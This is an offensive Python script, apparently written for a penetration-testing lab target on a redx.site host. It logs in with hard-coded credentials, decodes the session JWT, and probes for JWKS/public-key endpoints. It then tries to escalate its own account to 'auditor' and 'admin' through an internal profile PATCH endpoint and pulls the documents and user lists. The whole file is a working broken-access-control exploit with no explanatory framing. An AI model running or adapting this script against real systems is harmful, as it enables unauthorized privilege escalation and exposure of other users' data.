import json, urllib.request, traceback

BASE='https://21ef652b-0b43-4745-8a89-757408533160.redx.site'
UA='Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
out=[]
def log(k,v=''):
    out.append(k+('=' if v!='' else '')+ (v if isinstance(v,str) else json.dumps(v)))
def req(method, path, body=None, token=None, extra=None):
    h={'User-Agent':UA,'Content-Type':'application/json'}
    if token: h['Authorization']='Bearer '+token
    if extra: h.update(extra)
    data=json.dumps(body).encode() if body is not None else None
    r=urllib.request.Request(BASE+path, data=data, headers=h, method=method)
    try:
        with urllib.request.urlopen(r, timeout=30) as resp:
            return resp.status, resp.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8','replace')[:2000]
    except Exception as e:
        return -1, 'ERR '+repr(e)
try:
    s,b=req('POST','/api/auth/login',{'email':'alice@vaultsync.io','password':'Password123!'})
    log('LOGIN', s); log('LOGIN_BODY', b[:800])
    token=json.loads(b).get('token') or json.loads(b).get('access_token')
    log('TOKEN', token)
    for p in ['/.well-known/jwks.json','/api/.well-known/jwks.json','/api/auth/jwks','/api/auth/jwks.json','/api/jwks','/api/jwks.json','/api/auth/keys','/api/keys','/api/auth/public-key','/api/auth/publickey','/api/jwk']:
        s,b=req('GET',p,token=token)
        log('PROBE '+p, str(s)+' '+b[:500])
    UID=json.loads(b'{"x":1}'.decode()) if False else None
    import base64
    payload=json.loads(base64.urlsafe_b64decode(token.split('.')[1]+'==').decode())
    log('JWT_PAYLOAD', payload)
    uid=payload.get('sub')
    s,b=req('PATCH',f'/api/internal/users/{uid}/profile',{'role':'auditor'},token=token)
    log('PATCH_AUDITOR', str(s)+' '+b[:800])
    s,b=req('PATCH',f'/api/internal/users/{uid}/profile',{'role':'admin'},token=token)
    log('PATCH_ADMIN', str(s)+' '+b[:800])
    s,b=req('GET','/api/documents',token=token)
    log('DOCS', str(s)+' '+b[:1500])
    s,b=req('GET','/api/users',token=token)
    log('USERS', str(s)+' '+b[:800])
    s,b=req('POST','/api/auth/login',{'email':'alice@vaultsync.io','password':'Password123!'})
    log('RELOGIN', str(s)+' '+b[:600])
except Exception:
    out.append('FATAL '+traceback.format_exc())
open('ce-recon.txt','w').write('\n\n'.join(out))
